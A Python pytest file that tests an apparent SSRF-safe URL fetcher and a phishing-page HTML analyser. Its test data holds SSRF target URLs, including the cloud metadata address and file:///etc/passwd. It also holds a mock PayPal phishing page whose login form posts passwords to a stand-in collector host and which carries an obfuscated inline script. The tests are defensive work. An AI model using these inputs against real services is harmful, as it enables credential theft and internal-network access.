"""Unit tests for SSRF protection, DNS blocking, redirect limits, and HTML parsing."""

import socket

import httpx
import pytest

from app.core.config import Settings
from app.services.ssrf_fetcher import (
    SSRFBlockedError,
    extract_html_signals,
    fetch_url_safely,
    is_public_ip,
    resolve_and_validate_url,
)


@pytest.mark.parametrize(
    ("ip_str", "expected"),
    [
        ("8.8.8.8", True),
        ("93.184.216.34", True),
        ("127.0.0.1", False),
        ("10.0.0.1", False),
        ("172.16.5.4", False),
        ("192.168.1.10", False),
        ("169.254.169.254", False),
        ("100.64.0.1", False),
        ("0.0.0.0", False),
        ("::1", False),
        ("fc00::1", False),
        ("fe80::1", False),
        ("::ffff:127.0.0.1", False),
        ("::ffff:169.254.169.254", False),
    ],
)
def test_is_public_ip(ip_str: str, expected: bool) -> None:
    assert is_public_ip(ip_str) is expected


@pytest.mark.asyncio
async def test_resolve_and_validate_blocks_internal_hosts_ports_and_creds() -> None:
    with pytest.raises(SSRFBlockedError):
        await resolve_and_validate_url("http://127.0.0.1/admin")

    with pytest.raises(SSRFBlockedError):
        await resolve_and_validate_url("http://169.254.169.254/latest/meta-data/")

    with pytest.raises(SSRFBlockedError):
        await resolve_and_validate_url("http://localhost:8000/health")

    with pytest.raises(SSRFBlockedError):
        await resolve_and_validate_url("https://metadata.google.internal/computeMetadata/v1/")

    with pytest.raises(SSRFBlockedError):
        await resolve_and_validate_url("https://user:pass@example.com/")

    with pytest.raises(SSRFBlockedError):
        await resolve_and_validate_url("https://example.com:6379/")

    with pytest.raises(SSRFBlockedError):
        await resolve_and_validate_url("file:///etc/passwd")


@pytest.mark.asyncio
async def test_dns_resolving_to_private_ip_is_blocked(monkeypatch: pytest.MonkeyPatch) -> None:
    async def fake_getaddrinfo(*args: object, **kwargs: object) -> list[tuple[object, ...]]:
        return [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.20.30.40", 443)),
        ]

    loop = __import__("asyncio").get_running_loop()
    monkeypatch.setattr(loop, "getaddrinfo", fake_getaddrinfo)

    with pytest.raises(SSRFBlockedError, match="blocked non-public IP"):
        await resolve_and_validate_url("https://evil-rebind.example.com/login")


@pytest.mark.asyncio
async def test_fetch_url_safely_blocks_redirect_to_private_ip(
    monkeypatch: pytest.MonkeyPatch,
    test_settings: Settings,
) -> None:
    async def fake_getaddrinfo(
        host: str, port: int, *args: object, **kwargs: object
    ) -> list[tuple[object, ...]]:
        if host == "public.example.com":
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", port))]

    loop = __import__("asyncio").get_running_loop()
    monkeypatch.setattr(loop, "getaddrinfo", fake_getaddrinfo)

    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            status_code=302,
            headers={"Location": "http://127.0.0.1:80/secret"},
        )

    transport = httpx.MockTransport(handler)
    with pytest.raises(SSRFBlockedError):
        await fetch_url_safely(
            "https://public.example.com/start", test_settings, transport=transport
        )


def test_extract_html_signals_detects_links_and_forms() -> None:
    html = """
    <html>
      <head>
        <title>PayPal Security Verify</title>
        <meta http-equiv="refresh" content="5;url=https://evil.xyz">
      </head>
      <body>
        <a href="https://evil.xyz/steal">https://paypal.com/login</a>
        <form action="https://collector.top/post" method="POST">
          <input type="email" name="email" />
          <input type="password" name="password" />
        </form>
        <script>eval(atob("YWxlcnQoMSk="));</script>
      </body>
    </html>
    """
    signals = extract_html_signals(html, "https://paypa1-login.xyz")
    assert signals["title"] == "PayPal Security Verify"
    assert len(signals["links"]) == 1
    assert signals["links"][0]["href"] == "https://evil.xyz/steal"
    assert signals["forms"][0]["has_password"] is True
    assert signals["forms"][0]["action"] == "https://collector.top/post"
    assert len(signals["meta_refresh_targets"]) == 1
    assert "obfuscated_inline_script" in signals["inline_script_signals"]
